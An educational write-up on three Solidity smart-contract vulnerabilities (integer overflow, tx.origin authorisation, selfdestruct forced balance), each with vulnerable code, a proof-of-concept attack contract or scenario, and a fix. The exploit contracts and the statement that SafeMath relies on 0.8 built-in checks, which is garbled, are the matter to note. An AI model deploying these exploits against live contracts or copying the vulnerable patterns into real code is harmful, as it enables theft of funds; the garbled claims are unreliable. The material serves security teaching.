# Slither's Detector Documentation
[Detector-Documentation](https://github.com/crytic/slither/wiki/Detector-Documentation)

<br></br>

# Integer Over/Underflow

## Description
- In solidity, the balance of crypto accounts is defined as uint256 type.
- uint is an alias of uint256, and can have 2 ** 256-1 as the maximum value.
- If a value greater than uint256 maximum value, it overflows to 0, which is the minimum value.

## AS-IS
```solidity
pragma solidity ^0.5.16;

contract TimeLock {
    mapping(address => uint) public balances;
    mapping(address => uint) public lockTime;

    function deposit() external payable {
        balances[msg.sender] += msg.value;
        lockTime[msg.sender] = now + 1 weeks;
    }

    function increaseLockTime(uint _secondsToIncrease) public {
        lockTime[msg.sender] += _secondsToIncrease;
    }

    function withdraw() public {
        require(balances[msg.sender] > 0, "Insufficient funds");
        require(now > lockTime[msg.sender], "Lock time not expired");

        uint amount = balances[msg.sender];
        balances[msg.sender] = 0;

        (bool sent, ) = msg.sender.call.value(amount)("");
        require(sent, "Failed to send Ether");
    }
}
```

## Attack Scenario
1. Deploy TimeLock
2. Deploy Attack with address of TimeLock
3. Call Attack.attack sending 1 ether. You will immediately be able to withdraw your ether.
```solidity
contract Attack {
    TimeLock timeLock;

    constructor(TimeLock _timeLock) {
        timeLock = TimeLock(_timeLock);
    }

    fallback() external payable {}

    function attack() public payable {
        timeLock.deposit{value: msg.value}();
        /*
        if t = current lock time then we need to find x such that
        x + t = 2**256 = 0
        so x = -t
        2**256 = type(uint).max + 1
        so x = type(uint).max + 1 - t
        */
        timeLock.increaseLockTime(
            type(uint).max + 1 - timeLock.lockTime(address(this))
        );
        timeLock.withdraw();
    }
}
```

## TO-BE
- Use at least a 0.8 version of the Solidity compiler.
    - In Solidity 0.8, the compiler will automatically take care of checking for overflows and underflows.
- Use SafeMath v4.6.0(last updated) library
    - In June 2017, OpenZepplin created the “SafeMath” library aiming to check the underflow and overflow issues.
    - They implemented safe addition, subtraction, division, and multiplication, by carefully comparing the operators and operands before the operation.
    - SafeMath should only be used with Solidity 0.8 or later, because it relies on the compiler’s built in overflow checks
<br></br>

***
<br></br>
# Tx.origin 
## description
- msg.sender is refers to the address of an account or a smart contract which is directly calling a smart contract’s function.
- tx.origin is refers to the address of an account which is calling a smart contract’s function, only account address can be tx.origin.
- A vulnerability occurs in the contract by comparing `tx.origin` and `owner` 

## AS-IS
```
// SPDX-License-Identifier: GPL-3.0
pragma solidity <0.5.0;

// tx.origin for authorisation - a vulnerability
// Adapted for Solidity v. 0.4.17 to run Oyente properly
contract TestContract {
    address owner;

    function TestContract() public {
        owner = msg.sender;
    }

    function transferTo(address dest, uint amount) payable public {
        require(tx.origin == owner);
        dest.transfer(amount);
    }
}
```

### Attack Scenario

Bob is the owner of `TxOrigin`. Bob calls Eve's contract. Eve's contract calls `TxOrigin` and bypasses the `tx.origin` protection.

### AS-IS

```
    function transferTo(address dest, uint amount) payable public {
        require(tx.origin == owner);
        dest.transfer(amount);
    }
```

### To-Be

```
    function transferTo(address dest, uint amount) payable public {
        require(msg.sender == owner);
        dest.transfer(amount);
    }
```

***


# Suicide(selfdestruct) 

### original source
```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

// The goal of this game is to be the 7th player to deposit 1 Ether.
// Players can deposit only 1 Ether at a time.
// Winner will be able to withdraw all Ether.

/*
1. Deploy EtherGame
2. Players (say Alice and Bob) decides to play, deposits 1 Ether each.
2. Deploy Attack with address of EtherGame
3. Call Attack.attack sending 5 ether. This will break the game
   No one can become the winner.

What happened?
Attack forced the balance of EtherGame to equal 7 ether.
Now no one can deposit and the winner cannot be set.
*/

contract EtherGame {
    uint public targetAmount = 7 ether;
    address public winner;

    function deposit() public payable {
        require(msg.value == 1 ether, "You can only send 1 Ether");

        uint balance = address(this).balance;
        require(balance <= targetAmount, "Game is over");

        if (balance == targetAmount) {
            winner = msg.sender;
        }
    }

    function claimReward() public {
        require(msg.sender == winner, "Not winner");

        (bool sent, ) = msg.sender.call{value: address(this).balance}("");
        require(sent, "Failed to send Ether");
    }
}

// contract Attack {
//     EtherGame etherGame;

//     constructor(EtherGame _etherGame) {
//         etherGame = EtherGame(_etherGame);
//     }

//     function attack() public payable {
//         // You can simply break the game by sending ether so that
//         // the game balance >= 7 ether

//         // cast address to payable
//         address payable addr = payable(address(etherGame));
//         selfdestruct(addr);
//     }
// }
```

## description

The vulnerability in the EtherGame contract is that there is no upper limit on the total amount of Ether that can be deposited. An attacker can deploy a contract that sends enough Ether to the game contract to force the **`balance`** to exceed the **`targetAmount`** of 7 Ether, preventing any future deposits and leaving the winner unable to be set. This can break the game and make it impossible for anyone to win.

### Attack Scenario

1. Bob created and deployed a contract called EtherGame, where players become the owner by depositing 1 Ether each time, and the game ends when the total balance reaches 7 Ether.
2. Alice, who dislikes Bob, learns about the game and considers ways to exploit it.
3. Alice executes a front-running attack by monitoring the deposit transactions and using the selfdestruct function to cause the contract's balance to exceed the targetAmount of 7 Ether, preventing anyone from becoming the winner.


### As-IS
```
uint balance = address(this).balance;
require(balance <= targetAmount, "Game is over");
```

### To-Be
```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.17;

contract EtherGame {
    uint public targetAmount = 3 ether;
    uint public balance;
    address public winner;

    function deposit() public payable {
        require(msg.value == 1 ether, "You can only send 1 Ether");

        balance += msg.value;
        require(balance <= targetAmount, "Game is over");

        if (balance == targetAmount) {
            winner = msg.sender;
        }
    }

    function claimReward() public {
        require(msg.sender == winner, "Not winner");

        (bool sent, ) = msg.sender.call{value: balance}("");
        require(sent, "Failed to send Ether");
    }
}
```